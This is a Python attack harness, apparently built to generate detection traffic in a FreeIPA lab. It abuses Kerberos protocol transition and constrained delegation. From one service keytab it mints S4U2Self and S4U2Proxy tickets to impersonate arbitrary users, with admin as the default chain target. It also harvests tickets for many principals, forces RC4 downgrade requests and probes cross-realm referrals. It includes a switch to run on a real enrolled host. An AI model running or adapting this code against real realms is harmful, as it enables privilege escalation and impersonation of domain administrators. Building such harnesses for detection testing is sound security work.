#!/usr/bin/env python3
"""
attack.py -- Kerberos constrained-delegation / protocol-transition abuse harness
against the FreeIPA lab realm IPA.LAB.

Position assumed: the attacker controls the keytab of a service account
(HTTP/web.ipa.lab) that has protocol transition + constrained delegation configured
(see setup.sh). From that single keytab -- with NO victim password and NO victim TGT --
the attacker mints tickets as other users:

  s4u2self   S4U2Self: get a ticket to the service *as* an arbitrary user
  s4u2proxy  S4U2Proxy: forward that ticket to a backend service as the user
  chain      S4U2Self then S4U2Proxy -> full impersonation of a user at the backend
  mass       S4U2Self for many principals -> ticket harvesting / mass impersonation
  downgrade  request a ticket with RC4/arcfour only -> golden/overpass-the-hash tell
  crossrealm request a TGT for a foreign realm -> trust-hopping / cross-realm recon
  benign     S4U2Self for one ordinary user (negative-control traffic)

The dangerous move is `chain` against a privileged principal (admin): protocol
transition lets a compromised delegating service impersonate anyone, including
domain admins, to any backend it is allowed to delegate to.

Everything runs through a Kerberos client. In the lab that client lives inside the
FreeIPA container, so commands are wrapped with `podman exec`; against a real enrolled
host set IPA_EXEC="" and run on the host itself.
"""
import os
import shlex
import subprocess
import sys
import time

REALM = os.environ.get("IPA_REALM", "IPA.LAB")
CONTAINER = os.environ.get("IPA_CONTAINER", "freeipa-server")
# wrapper that drops us into a shell *on the Kerberos client*
EXEC = os.environ.get("IPA_EXEC", "")  # empty = run kinit/kvno on this (enrolled) host
SVC = os.environ.get("ATTACK_SVC", "HTTP/web.ipa.lab")
BACKEND = os.environ.get("ATTACK_BACKEND", "ldap/ipa1.ipa.lab")
KEYTAB = os.environ.get("ATTACK_KEYTAB", "/tmp/web.keytab")
CC = os.environ.get("ATTACK_CC", "/tmp/atk.cc")
FOREIGN_REALM = os.environ.get("ATTACK_FOREIGN_REALM", "HOMELAB.LOCAL")
PACE = float(os.environ.get("ATTACK_PACE", "0.25"))  # spacing between KDC round-trips


def run(script):
    """Run a shell snippet on the Kerberos client and return (rc, output)."""
    if EXEC:
        argv = shlex.split(EXEC) + [script]
    else:
        argv = ["bash", "-lc", script]
    p = subprocess.run(argv, capture_output=True, text=True)
    return p.returncode, (p.stdout + p.stderr).strip()


def svc_tgt():
    """kinit the attacker service from its keytab into a dedicated ccache."""
    return run(f"export KRB5CCNAME={CC}; kdestroy -A 2>/dev/null; "
               f"kinit -kt {KEYTAB} {SVC} 2>&1 && echo TGT_OK")


def kvno(args, ccname=None):
    cc = ccname or CC
    rc, out = run(f"export KRB5CCNAME={cc}; kvno {args} 2>&1")
    return rc, out


def s4u2self(victim):
    print(f"[S4U2Self] {SVC} mints a ticket to itself AS {victim}")
    rc, out = kvno(f"-U {victim} {SVC}")
    print("   " + out.splitlines()[-1] if out else "   (no output)")
    time.sleep(PACE)


def s4u2proxy(victim):
    print(f"[S4U2Proxy] {SVC} forwards {victim}'s identity to {BACKEND}")
    rc, out = kvno(f"-U {victim} -P {BACKEND}")
    print("   " + (out.splitlines()[-1] if out else "(no output)"))
    time.sleep(PACE)


def chain(victim):
    print(f"=== constrained-delegation impersonation chain: become {victim} at {BACKEND} ===")
    svc_tgt()
    time.sleep(PACE)
    s4u2self(victim)
    s4u2proxy(victim)


def mass(n=8):
    print(f"=== mass S4U2Self: harvest tickets for {n} principals from one keytab ===")
    svc_tgt()
    time.sleep(PACE)
    # distinct non-privileged victims so each is its own S4U2Self (100821) event
    pool = ["alice", "bob", "carol", "dave", "eve", "frank"]
    for i in range(n):
        s4u2self(pool[i % len(pool)])


def downgrade(victim="alice"):
    print(f"=== encryption downgrade: request RC4/arcfour ticket (golden/overpass tell) ===")
    svc_tgt()
    time.sleep(PACE)
    # force a weak-enctype request via a throwaway krb5.conf; the KDC logs the
    # requested etype list even when it refuses to issue an RC4 service ticket.
    weak = ("[libdefaults]\\n default_tgs_enctypes = arcfour-hmac-md5\\n "
            "default_tkt_enctypes = arcfour-hmac-md5\\n permitted_enctypes = arcfour-hmac-md5\\n")
    rc, out = run(
        f"export KRB5CCNAME={CC}; printf '{weak}' > /tmp/weak.conf; "
        f"KRB5_CONFIG=/etc/krb5.conf:/tmp/weak.conf kvno -e arcfour-hmac-md5 -U {victim} {SVC} 2>&1; "
        f"rm -f /tmp/weak.conf")
    print("   " + (out.splitlines()[-1] if out else "(no output)"))
    time.sleep(PACE)


def crossrealm(service=None):
    svc = service or f"HTTP/host.{FOREIGN_REALM.lower()}@{FOREIGN_REALM}"
    print(f"=== cross-realm: request a ticket into foreign realm {FOREIGN_REALM} ===")
    svc_tgt()
    time.sleep(PACE)
    # asking for a service in a foreign realm makes the KDC log a referral TGT request
    # (krbtgt/FOREIGN@LOCAL) -- trust-hopping recon, visible even with no trust present.
    rc, out = kvno(shlex.quote(svc))
    print("   " + (out.splitlines()[-1] if out else "(no output)"))
    time.sleep(PACE)


def benign():
    print("=== benign: ordinary S4U2Self for a non-privileged user ===")
    svc_tgt()
    time.sleep(PACE)
    s4u2self("alice")


USAGE = "usage: attack.py {s4u2self <user>|s4u2proxy <user>|chain <user>|mass [n]|downgrade|crossrealm|benign}"


def main(argv):
    if not argv:
        print(USAGE); return 2
    cmd, rest = argv[0], argv[1:]
    if cmd == "s4u2self":
        svc_tgt(); s4u2self(rest[0] if rest else "alice")
    elif cmd == "s4u2proxy":
        svc_tgt(); s4u2proxy(rest[0] if rest else "alice")
    elif cmd == "chain":
        chain(rest[0] if rest else "admin")
    elif cmd == "mass":
        mass(int(rest[0]) if rest else 8)
    elif cmd == "downgrade":
        downgrade(rest[0] if rest else "alice")
    elif cmd == "crossrealm":
        crossrealm(rest[0] if rest else None)
    elif cmd == "benign":
        benign()
    else:
        print(USAGE); return 2
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
